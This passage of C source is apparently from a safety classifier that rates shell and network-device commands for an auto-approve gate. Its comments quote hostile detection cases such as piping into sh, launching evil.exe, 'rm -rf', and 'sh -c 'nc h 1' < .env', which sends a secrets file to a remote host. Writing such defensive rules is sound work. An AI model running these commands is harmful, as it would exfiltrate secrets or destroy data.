 * quote_step() directly rather than reusing scan_redirects(), which treats
 * any '>' as a write -- correct for a real shell, wrong here. */
static CmdSafetyLevel scan_device_redirect_mode(const char *seg, size_t seg_len,
                                                 QuoteMode mode, CmdPlatform platform)
{
    const char *end = seg + seg_len;
    const char *p = seg;
    QuoteScan qs;
    /* NX-OS has genuine shell-style redirection; VyOS's operational mode is
     * bash underneath and HP Comware's CLI also writes a file on a bare
     * '>' before any display filter -- everywhere else (IOS, ASA, Junos,
     * ...) '>' is never special outside a filter pattern. */
    if (platform != CMD_PLATFORM_CISCO_NXOS && platform != CMD_PLATFORM_VYOS &&
        platform != CMD_PLATFORM_HP_COMWARE)
        return CMD_READ;
    quote_scan_init(&qs, mode);

    while (p < end) {
        const char *here = p;
        if (!quote_step(&qs, &p, end)) continue;
        if (*here == '|') break;                    /* display filter from here */
        if (*here != '>') continue;

        const char *r = here + 1;
        if (r < end && *r == '>') r++;             /* ">>" append */
        while (r < end && (*r == ' ' || *r == '\t')) r++;
        if (r >= end) continue;                     /* nothing follows: not a write */
        return CMD_WRITE;
    }
    return CMD_READ;
}

/* One quoting-mode reading of the floor: scans the segment's active
 * characters for "||", a single "|", and an output redirect, and returns
 * the worst level any of them implies. reason_buf/reason_buf_size follow
 * the same "only the first UNKNOWN-or-worse finding gets a reason"
 * convention classify_pass() itself uses -- the caller passes NULL/0 once
 * a reason has already been captured. */
static CmdSafetyLevel device_shell_floor_mode(const char *seg, size_t seg_len,
                                               QuoteMode mode, CmdPlatform platform,
                                               char *reason_buf, size_t reason_buf_size)
{
    CmdSafetyLevel floor = CMD_READ;
    const char *end = seg + seg_len;
    const char *p = seg;
    int in_filter = 0;   /* past the first display-filter "|" */
    QuoteScan qs;
    quote_scan_init(&qs, mode);

    CmdSafetyLevel redir = scan_device_redirect_mode(seg, seg_len, mode, platform);
    if (redir > floor) {
        floor = redir;
        if (reason_buf && reason_buf_size > 0)
            snprintf(reason_buf, reason_buf_size,
                     "output redirection writes to the device filesystem");
    }

    while (p < end) {
        const char *here = p;
        if (!quote_step(&qs, &p, end)) continue;

        /* A lone '&' backgrounds what precedes it and starts a new shell
         * command with whatever follows it -- device platforms don't split
         * on it at the top level the way Linux and an unresolved platform
         * do (classify_pass() gates that split on platform), so this floor
         * has to catch it itself, the same way it already catches "||":
         * read the way a real Linux shell would read it, never counted for
         * less than UNKNOWN outside a filter pattern (or, inside one, only
         * when the Linux reading is WRITE or worse). Never a redirect's own
         * '&' ("2>&1", "&>file"), never "&&" (already a top-level split on
         * every platform), and never a trailing '&' with nothing after it
         * (plain backgrounding, nothing further to classify). */
        if (*here == '&' && !(here + 1 < end && here[1] == '&') &&
            !(here + 1 < end && here[1] == '>') &&
            !(here > seg && here[-1] == '>')) {
            const char *rem = here + 1;
            while (rem < end && (*rem == ' ' || *rem == '\t')) rem++;
            if (rem >= end) continue;
            CmdSafetyLevel rl = classify_linux_segment(rem, (size_t)(end - rem), NULL, 0);
            if (!in_filter) {
                if (rl < CMD_UNKNOWN) rl = CMD_UNKNOWN;
            } else if (rl < CMD_WRITE) {
                rl = CMD_READ;
            }
            if (rl > floor) {
                floor = rl;
                if (reason_buf && reason_buf_size > 0)
                    snprintf(reason_buf, reason_buf_size,
                             "&: backgrounds and runs a shell command");
            }
            continue;
        }

        if (*here != '|') continue;

        if ((here + 1) < end && here[1] == '|') {
            /* Rule 1: "||" in the command itself is never a display
             * filter. What comes after it runs as a shell command if the
             * first part fails, read the way a real Linux shell would read
             * it, and never counts for less than UNKNOWN. Inside a filter
             * pattern ("| include a||b") it is regex alternation, so there
             * it only raises the floor when the Linux reading of the rest
             * is WRITE or worse. classify_linux_segment() reads only the
             * first command of the remainder, so scanning continues after
             * the "||" (its second '|' skipped, so it is not re-read as a
             * single pipe): a later "| sh" in the remainder still meets
             * rule 2. */
            const char *rem = here + 2;
            CmdSafetyLevel rl = classify_linux_segment(rem, (size_t)(end - rem),
                                                         NULL, 0);
            if (!in_filter) {
                if (rl < CMD_UNKNOWN) rl = CMD_UNKNOWN;
            } else if (rl < CMD_WRITE) {
                rl = CMD_READ;
            }
            if (rl > floor) {
                floor = rl;
                if (reason_buf && reason_buf_size > 0)
                    snprintf(reason_buf, reason_buf_size,
                             "||: runs a shell command when the first part fails");
            }
            p = here + 2;
            continue;
        }

        /* Rule 2: a single active '|', or '|&' (a bash-ism that also
         * redirects stderr into the pipe) -- look at what it feeds. */
        int amp = (here + 1) < end && here[1] == '&';
        in_filter = 1;
        const char *tgt_start = here + (amp ? 2 : 1);
        CmdSafetyLevel pipe_level = scan_pipe_target(tgt_start);
        if (pipe_level > floor) {
            floor = pipe_level;
            if (reason_buf && reason_buf_size > 0)
                snprintf(reason_buf, reason_buf_size,
                         "pipe target runs a shell or interpreter");
        }
        if (pipe_level < CMD_WRITE) {
            const char *tp = tgt_start;
            const char *ts;
            size_t tl;
            if (next_token(&tp, &ts, &tl) && filter_word_writes(platform, ts, tl)) {
                if (CMD_WRITE > floor) {
                    floor = CMD_WRITE;
                    if (reason_buf && reason_buf_size > 0)
                        snprintf(reason_buf, reason_buf_size,
                                 "pipe to %.*s: writes to the device filesystem",
                                 (int)tl, ts);
                }
            }
        }
        if (amp) p = here + 2;
    }
    return floor;
}

/* The floor applied in classify_pass() to every platform except Linux and
 * Unknown (which already get the full shell reading on their own terms).
 * Reads the segment under both quoting modes and takes the worse. */
static CmdSafetyLevel device_shell_floor(const char *seg, size_t seg_len, CmdPlatform platform,
                                          char *reason_buf, size_t reason_buf_size)
{
    char reason_a[128];
    char reason_b[128];
    reason_a[0] = '\0';
    reason_b[0] = '\0';

    QuoteMode saved = tok_mode;
    tok_mode = QMODE_POSIX;
    CmdSafetyLevel a = device_shell_floor_mode(seg, seg_len, QMODE_POSIX, platform,
                            reason_buf ? reason_a : NULL,
                            reason_buf ? sizeof reason_a : 0);
    tok_mode = QMODE_PWSH;
    CmdSafetyLevel b = device_shell_floor_mode(seg, seg_len, QMODE_PWSH, platform,
                            reason_buf ? reason_b : NULL,
                            reason_buf ? sizeof reason_b : 0);
    tok_mode = saved;

    if (a >= b) {
        if (reason_buf && reason_buf_size > 0 && reason_a[0])
            snprintf(reason_buf, reason_buf_size, "%s", reason_a);
        return a;
    }
    if (reason_buf && reason_buf_size > 0 && reason_b[0])
        snprintf(reason_buf, reason_buf_size, "%s", reason_b);
    return b;
}

/* ----- Top-level command classification ----- */

/* The one classification pass. Returns the worst category across the
 * command's segments and, when mask_out is non-NULL, the set of every
 * category present -- see CMD_MASK_OF in the header for why the set
 * matters to the auto-approve gate. */
static CmdSafetyLevel classify_pass(const char *command, CmdPlatform platform,
                                    QuoteMode mode,
                                    char *reason_buf, size_t reason_buf_size,
                                    unsigned *mask_out)
{
    CmdSafetyLevel worst = CMD_READ;
    unsigned mask = 0;
    const char *p = command;
    const char *cmd_end = command + strlen(command);
    int is_pipe_target = 0;
    int outer_piped = seg_piped_in;
    QuoteScan qs;
    int saved_cmd_rules = sens_cmd_rules;
    int saved_caret = sens_caret_ruleset;
    int line_sends = sens_sends;
    quote_scan_init(&qs, mode);
    tok_mode = mode;
    /* The command rules of the sensitive-read check belong to the Linux
     * reading of a line: LINUX, and UNKNOWN (auto, local PowerShell, cmd). */
    sens_cmd_rules = (platform == CMD_PLATFORM_LINUX || platform == CMD_PLATFORM_UNKNOWN);
    sens_caret_ruleset = (platform == CMD_PLATFORM_UNKNOWN);

    while (*p) {
        while (*p == ' ' || *p == '\t') p++;
        if (!*p) break;

        const char *seg_start = p;
        while (*p) {
            const char *here = p;
            /* Quoted or escaped characters never split; quote_step has
             * already moved p past them. */
            if (!quote_step(&qs, &p, cmd_end)) continue;
            p = here;
            {
                /* M1: every device platform uses | as a display filter,
                 * not a shell pipe -- only Linux splits on it (fixes F2).
                 * So does an unresolved platform, which is Linux plus an
                 * overlay: without the split, everything after the first
                 * '|' went unclassified ("cat x | sh" came out READ). */
                if (*p == '|' && (platform == CMD_PLATFORM_LINUX ||
                                  platform == CMD_PLATFORM_UNKNOWN)) break;
                if (*p == ';') break;
                if (*p == '&' && *(p+1) == '&') break;
                /* A lone '&' -- the background operator, and PowerShell's
                 * call operator, as in "& Remove-Item ..." -- is also a
                 * separator on Linux and an unresolved platform, but
                 * never when it's part of a redirect (">&2",
                 * "&>/dev/null", "2>&1"): those never split. Before this,
                 * next_token() treated a bare '&' as end-of-input, so an
                 * unsplit segment starting with '&' never reached a first
                 * token and classified READ: a call-operator launch of
                 * evil.exe, and a background "cat x" ahead of a
                 * destructive "rm -rf", both did (classifier holes v1.2.9
                 * audit). */
                if (*p == '&' &&
                    (platform == CMD_PLATFORM_LINUX ||
                     platform == CMD_PLATFORM_UNKNOWN) &&
                    *(p + 1) != '>' &&
                    !(p > command && *(p - 1) == '>'))
                    break;
            }
            p++;
        }
        size_t seg_len = (size_t)(p - seg_start);

        CmdSafetyLevel seg_level;

        seg_inner_mask = 0;
        seg_piped_in = outer_piped || is_pipe_target;
        int piped_secret = seg_piped_in && sens_phrase[0];
        sens_sends = 0;
        switch (platform) {
        case CMD_PLATFORM_CISCO_IOS:
            seg_level = classify_net_segment(&netrules_cisco_ios, seg_start,
                            worst == CMD_READ ? reason_buf : NULL,
                            worst == CMD_READ ? reason_buf_size : 0);
            break;
        case CMD_PLATFORM_CISCO_NXOS:
            seg_level = classify_net_segment(&netrules_cisco_nxos, seg_start,
                            worst == CMD_READ ? reason_buf : NULL,
                            worst == CMD_READ ? reason_buf_size : 0);
            break;
        case CMD_PLATFORM_CISCO_ASA:
            seg_level = classify_net_segment(&netrules_cisco_asa, seg_start,
                            worst == CMD_READ ? reason_buf : NULL,
                            worst == CMD_READ ? reason_buf_size : 0);
            break;
        case CMD_PLATFORM_ARUBA_CX:
            seg_level = classify_net_segment(&netrules_aruba_cx, seg_start,
                            worst == CMD_READ ? reason_buf : NULL,
                            worst == CMD_READ ? reason_buf_size : 0);
            break;
        case CMD_PLATFORM_ARUBA_OS:
            seg_level = classify_net_segment(&netrules_aruba_os, seg_start,
                            worst == CMD_READ ? reason_buf : NULL,
                            worst == CMD_READ ? reason_buf_size : 0);
            break;
        case CMD_PLATFORM_PANOS:
            seg_level = classify_net_segment(&netrules_panos, seg_start,
                            worst == CMD_READ ? reason_buf : NULL,
                            worst == CMD_READ ? reason_buf_size : 0);
            break;
        case CMD_PLATFORM_HP_PROCURVE:
            seg_level = classify_net_segment(&netrules_hp_procurve, seg_start,
                            worst == CMD_READ ? reason_buf : NULL,
                            worst == CMD_READ ? reason_buf_size : 0);
            break;
        case CMD_PLATFORM_HP_COMWARE:
            seg_level = classify_hp_comware_segment(seg_start, seg_len,
                            worst == CMD_READ ? reason_buf : NULL,
                            worst == CMD_READ ? reason_buf_size : 0);
            break;
        case CMD_PLATFORM_JUNOS:
            seg_level = classify_junos_segment(seg_start, seg_len,
                            worst == CMD_READ ? reason_buf : NULL,
                            worst == CMD_READ ? reason_buf_size : 0);
            break;
        case CMD_PLATFORM_FORTIOS:
            seg_level = classify_net_segment(&netrules_fortios, seg_start,
                            worst == CMD_READ ? reason_buf : NULL,
                            worst == CMD_READ ? reason_buf_size : 0);
            break;
        case CMD_PLATFORM_VYOS:
            seg_level = classify_vyos_segment(seg_start, seg_len,
                            worst == CMD_READ ? reason_buf : NULL,
                            worst == CMD_READ ? reason_buf_size : 0);
            break;
        case CMD_PLATFORM_MIKROTIK:
            seg_level = classify_mikrotik_segment(seg_start, seg_len,
                            worst == CMD_READ ? reason_buf : NULL,
                            worst == CMD_READ ? reason_buf_size : 0);
            break;
        case CMD_PLATFORM_UNKNOWN:
            seg_level = classify_unknown_segment(seg_start, seg_len,
                            worst == CMD_READ ? reason_buf : NULL,
                            worst == CMD_READ ? reason_buf_size : 0);
            break;
        case CMD_PLATFORM_LINUX:
        default:
            seg_level = classify_linux_segment(seg_start, seg_len,
                            worst == CMD_READ ? reason_buf : NULL,
                            worst == CMD_READ ? reason_buf_size : 0);
            break;
        }

        /* Device-platform shell-metacharacter floor (see the comment
         * above device_shell_floor()): Linux and an unresolved platform
         * already get the full shell reading above, everything else gets
         * this minimum on top of whatever its own classifier decided.
         * Never lowers seg_level, and only supplies a reason when it is
         * the one raising the level and a reason has not already been
         * captured for this command (the same worst == CMD_READ gate the
         * per-platform calls above use). */
        if (platform != CMD_PLATFORM_LINUX && platform != CMD_PLATFORM_UNKNOWN) {
            char floor_reason[256];
            floor_reason[0] = '\0';
            CmdSafetyLevel floor = device_shell_floor(seg_start, seg_len, platform,
                            worst == CMD_READ ? floor_reason : NULL,
                            worst == CMD_READ ? sizeof floor_reason : 0);
            if (floor > seg_level) {
                seg_level = floor;
                if (worst == CMD_READ && reason_buf && reason_buf_size > 0 &&
                    floor_reason[0])
                    snprintf(reason_buf, reason_buf_size, "%s", floor_reason);
            }
        }

        /* Sensitive paths and variables, under every platform ruleset: this
         * runs for whichever classifier rated the segment, so a device
         * ruleset that returned early cannot hide a credentials read. It
         * runs after a phrase was found too: a UNC path further on still
         * makes the line ask. */
        sens_scan_text(seg_start, seg_len);
        if (!sens_phrase[0]) sens_config_display(platform, seg_start);
        int sends = sens_sends;

        if (is_pipe_target) {
            CmdSafetyLevel pipe_level = scan_pipe_target(seg_start);
            if (pipe_level > seg_level) seg_level = pipe_level;
        }

        /* What an inner command line (sh -c, eval, watch, xargs) ran adds its
         * whole mask to the segment's. */
        unsigned wrapper_mask = seg_inner_mask;

        {
            char sub_reason[256];
            unsigned sub_mask = 0;
            sub_reason[0] = '\0';
            CmdSafetyLevel sub = seg_substitution_level(seg_start, seg_len, platform,
                                                         &sub_mask, sub_reason,
                                                         sizeof sub_reason);
            tok_mode = mode; /* the inner classification ran its own passes */
            wrapper_mask |= sub_mask;
            if (sub > seg_level) {
                if (worst == CMD_READ && reason_buf && reason_buf_size > 0) {
                    if (sub_reason[0])
                        snprintf(reason_buf, reason_buf_size,
                                 "command substitution: runs a command the rules cannot see (%s)",
                                 sub_reason);
                    else
                        snprintf(reason_buf, reason_buf_size,
                                 "command substitution: runs a command the rules cannot see");
                }
                seg_level = sub;
            }
        }

        if (sends && seg_level < CMD_WRITE &&
            sens_send_reaches(sends, seg_start, seg_len, piped_secret)) {
            seg_level = CMD_WRITE;
            if (worst == CMD_READ && reason_buf && reason_buf_size > 0)
                snprintf(reason_buf, reason_buf_size, "sends a secret to another host");
        }
        /* An outer command may hand its input to this one: "sh -c 'nc h 1'
         * < .env". */
        line_sends |= sends;

        if (seg_level > worst) worst = seg_level;
        mask |= CMD_MASK_OF(seg_level) | wrapper_mask;
        /* No early-out on CRITICAL: every remaining segment still has
         * to contribute its bit to the mask. */

        is_pipe_target = (*p == '|' && *(p+1) != '|');
        if (*p == '|' && *(p+1) == '|') p += 2;
        else if (*p == '|' && *(p+1) == '&') p += 2;   /* "|&": stderr+stdout pipe */
        else if (*p == '&' && *(p+1) == '&') p += 2;
        else if (*p) p++;
    }

    sens_cmd_rules = saved_cmd_rules;
    sens_caret_ruleset = saved_caret;
    sens_sends = line_sends;
    seg_piped_in = outer_piped;
    if (mask_out) *mask_out = mask ? mask : CMD_MASK_OF(CMD_READ);
    return worst;
}

/* The one classification entry point. Reads the command under the POSIX
 * quoting rules; if the PowerShell reading would activate different
 * metacharacters, or a quote or escape is left open, the command is
 * ambiguous -- see "Quoting model" above -- and the result is the worse of
 * both readings, never better than CMD_UNKNOWN. */
static CmdSafetyLevel classify_core_body(const char *command, CmdPlatform platform,
                                         char *reason_buf, size_t reason_buf_size,
                                         unsigned *mask_out)
{
    if (!command || !command[0]) {
        if (reason_buf && reason_buf_size > 0)
            reason_buf[0] = '\0';
        if (mask_out) *mask_out = CMD_MASK_OF(CMD_READ);
        return CMD_READ;
    }

    QuoteMode saved_mode = tok_mode;
    unsigned mask_a = 0;
    CmdSafetyLevel level_a = classify_pass(command, platform, QMODE_POSIX,
                                           reason_buf, reason_buf_size, &mask_a);
    /* On an unresolved platform the command may reach PowerShell, which
     * also takes the typographic quotes as string delimiters: any of them
     * makes the quoting shell-dependent. When the two readings differ only
     * in where words split (an escaped blank, "My\ File"), both readings
     * are classified and the worse taken, without the UNKNOWN floor: the
     * segments are the same, only a flag could hide in one reading. */
    int typo = (platform == CMD_PLATFORM_UNKNOWN && has_typo_quote(command));
    int metas_agree = !typo && quoting_agrees(command, 0);
    if (metas_agree && quoting_agrees(command, 1)) {
        tok_mode = saved_mode;
        if (mask_out) *mask_out = mask_a;
        return level_a;
    }

    char reason_b[256];
    unsigned mask_b = 0;
    reason_b[0] = '\0';
    CmdSafetyLevel level_b = classify_pass(command, platform, QMODE_PWSH,
                                           reason_b, sizeof reason_b, &mask_b);
    tok_mode = saved_mode;
    CmdSafetyLevel worst = level_a;
    if (level_b > worst) {
        worst = level_b;
        if (reason_buf && reason_buf_size > 0)
            snprintf(reason_buf, reason_buf_size, "%s", reason_b);
    }
    if (metas_agree) {
        if (mask_out) *mask_out = mask_a | mask_b;
        return worst;
    }
    if (worst < CMD_UNKNOWN) {
        worst = CMD_UNKNOWN;
        if (reason_buf && reason_buf_size > 0)
            snprintf(reason_buf, reason_buf_size,
                     "unbalanced or shell-dependent quoting");
    }
    if (mask_out) *mask_out = mask_a | mask_b | CMD_MASK_OF(CMD_UNKNOWN);
    return worst;
}

/* The class reason of a command above READ is never blank and never ends in a
 * bare prefix ("sh -c: "). The rules name their own reasons; this is the net
 * for a path that wrote none, or a prefix with nothing after it. It changes
 * no level. */
static void reason_finalize(const char *command, CmdSafetyLevel level,
                            char *reason_buf, size_t reason_buf_size)
{
    size_t n;
    if (!reason_buf || reason_buf_size == 0) return;
    n = strlen(reason_buf);
    /* Bare means ": " at the end (a prefix with nothing after it). A reason
     * whose last word ends in a colon because the COMMAND does ("bootflash:")
     * is left as it is. */
    if (n >= 2 && reason_buf[n - 1] == ' ' && reason_buf[n - 2] == ':') {
        while (n > 0 && (reason_buf[n - 1] == ' ' || reason_buf[n - 1] == ':')) n--;
        /* "<prefix>: " with nothing after it */
        char tmp[256];
        snprintf(tmp, sizeof tmp, "%.*s", (int)(n < sizeof tmp ? n : sizeof tmp - 1), reason_buf);
        snprintf(reason_buf, reason_buf_size,
                 "%s: the rules found nothing more specific to say", tmp);
        if (n == 0) reason_buf[0] = '\0';
    }
    if (level > CMD_READ && reason_buf[0] == '\0') {
        if (scan_redirects(command, strlen(command)) >= level)
            snprintf(reason_buf, reason_buf_size, "output redirection writes to a file");
        else if (level == CMD_UNKNOWN)
            snprintf(reason_buf, reason_buf_size, "no rule recognises this command line");
        else if (level == CMD_WRITE)
            snprintf(reason_buf, reason_buf_size, "a rule rates this command as changing state");
        else
            snprintf(reason_buf, reason_buf_size,
                     "a rule rates this command as able to cause an outage or data loss");
    }
}

CmdSafetyLevel classify_core(const char *command, CmdPlatform platform,
                                    char *reason_buf, size_t reason_buf_size,
                                    unsigned *mask_out)
{
    CmdSafetyLevel level;
    if (reason_buf && reason_buf_size > 0) reason_buf[0] = '\0';
    if (sens_core_depth++ == 0) {   /* a top-level call: a fresh work budget */
        sens_work_reset(command ? strlen(command) : 0);
        sens_in_subst = 0;
        sens_line_hands_on = command && sens_line_can_hand_on(command, strlen(command));
    }
    level = classify_core_body(command, platform, reason_buf, reason_buf_size, mask_out);
    if (sens_core_depth == 1 && command) sens_scan_extglob(command, strlen(command));
    sens_core_depth--;
    if (command) reason_finalize(command, level, reason_buf, reason_buf_size);
    return level;
}

/* Every entry point comes through here: it resets the sensitive-read phrase,
 * classifies, and, when any pass at any depth found a sensitive read, adds
 * CMD_MASK_SENSITIVE and lifts READ to UNKNOWN in the level and the mask (the
 * whole line's: which segment read the secret is not kept). `why`, when
 * non-NULL, receives the phrase if it is still empty; `level_out` the worst
 * class. */
static unsigned classify_mask_top(const char *command, CmdPlatform platform,
                                  char *why, char *class_reason, size_t class_cap,
                                  CmdSafetyLevel *level_out)
{
    unsigned mask = CMD_MASK_OF(CMD_READ);
    sens_phrase[0] = '\0';
    sens_net_reset();
    CmdSafetyLevel level = classify_core(command, platform, class_reason, class_cap, &mask);
    if (sens_net_any || sens_net_unread || sens_work_out) {
        /* Name the share as well, or a card that asks under Auto-approve
         * would not say why. */
        size_t used = strlen(sens_phrase);
        mask |= CMD_MASK_ASKS;
        if (!used)
            (void)sens_net_phrase_build(sens_phrase, sizeof sens_phrase);
        else if (sens_net_any && used + sizeof "; " SENS_NET_PREFIX <= sizeof sens_phrase)
            memcpy(sens_phrase + used, "; " SENS_NET_PREFIX, sizeof "; " SENS_NET_PREFIX);
    }
    if (sens_phrase[0]) {
        mask |= CMD_MASK_SENSITIVE;
        if (mask & CMD_MASK_OF(CMD_READ))
            mask = (mask & ~CMD_MASK_OF(CMD_READ)) | CMD_MASK_OF(CMD_UNKNOWN);
        if (level < CMD_UNKNOWN) {
            level = CMD_UNKNOWN;
            if (class_reason && class_cap > 0) snprintf(class_reason, class_cap, "%s", sens_phrase);
        }
        if (why && !why[0]) snprintf(why, CMD_REASON_MAX, "%s", sens_phrase);
    }
    if (level_out) *level_out = level;
    return mask;
}

CmdSafetyLevel cmd_classify_ex(const char *command, CmdPlatform platform,
                                char *reason_buf, size_t reason_buf_size)
{
    CmdSafetyLevel level;
    (void)classify_mask_top(command, platform, NULL, reason_buf, reason_buf_size, &level);
    return level;
}

CmdSafetyLevel cmd_classify(const char *command, CmdPlatform platform)
{
    return cmd_classify_ex(command, platform, NULL, 0);
}

unsigned cmd_classify_mask(const char *command, CmdPlatform platform)
{
    return classify_mask_top(command, platform, NULL, NULL, 0, NULL);
}

/* ----- A session whose resolved platform host output has contradicted -----
 * CMD_PLATFORM_UNKNOWN is not a strictest ruleset: it is never looser than
 * Linux, but it is looser than every device ruleset somewhere (IOS's "copy
 * running-config startup-config" is CRITICAL under IOS and only UNKNOWN
 * under UNKNOWN; Junos's "file delete" CRITICAL against READ). So a
 * contradicted session keeps its resolved platform and is judged under BOTH
 * rulesets, taking the worse of the two -- never looser than either. */

static int session_needs_second_ruleset(CmdPlatform platform, int contradicted)
{
    return contradicted && platform != CMD_PLATFORM_UNKNOWN;
}

CmdSafetyLevel cmd_classify_session(const char *command, CmdPlatform platform,
                                    int contradicted)
{
    CmdSafetyLevel level = cmd_classify(command, platform);
    if (session_needs_second_ruleset(platform, contradicted)) {
        CmdSafetyLevel other = cmd_classify(command, CMD_PLATFORM_UNKNOWN);
        if (other > level) level = other;
    }
    return level;
}

unsigned cmd_classify_mask_session_ex(const char *command, CmdPlatform platform,
                                      int contradicted, char *reason, size_t reason_cap)
{
    char why[CMD_REASON_MAX];
    char cls[256];
    char cls2[256];
    CmdSafetyLevel lvl, lvl2;
    why[0] = '\0';
    cls[0] = '\0';
    cls2[0] = '\0';
    unsigned mask = classify_mask_top(command, platform, why, cls, sizeof cls, &lvl);
    if (session_needs_second_ruleset(platform, contradicted)) {
        mask |= classify_mask_top(command, CMD_PLATFORM_UNKNOWN, why, cls2, sizeof cls2, &lvl2);
        if (lvl2 > lvl) snprintf(cls, sizeof cls, "%s", cls2);
        /* one ruleset may know the display, the other call it a read */
        if (mask & CMD_MASK_SENSITIVE) mask &= ~CMD_MASK_OF(CMD_READ);
    }
    if (reason && reason_cap > 0)
        snprintf(reason, reason_cap, "%s", (mask & CMD_MASK_SENSITIVE) ? why : cls);
    return mask;
}

unsigned cmd_classify_mask_session(const char *command, CmdPlatform platform,
                                   int contradicted)
{
    return cmd_classify_mask_session_ex(command, platform, contradicted, NULL, 0);
}
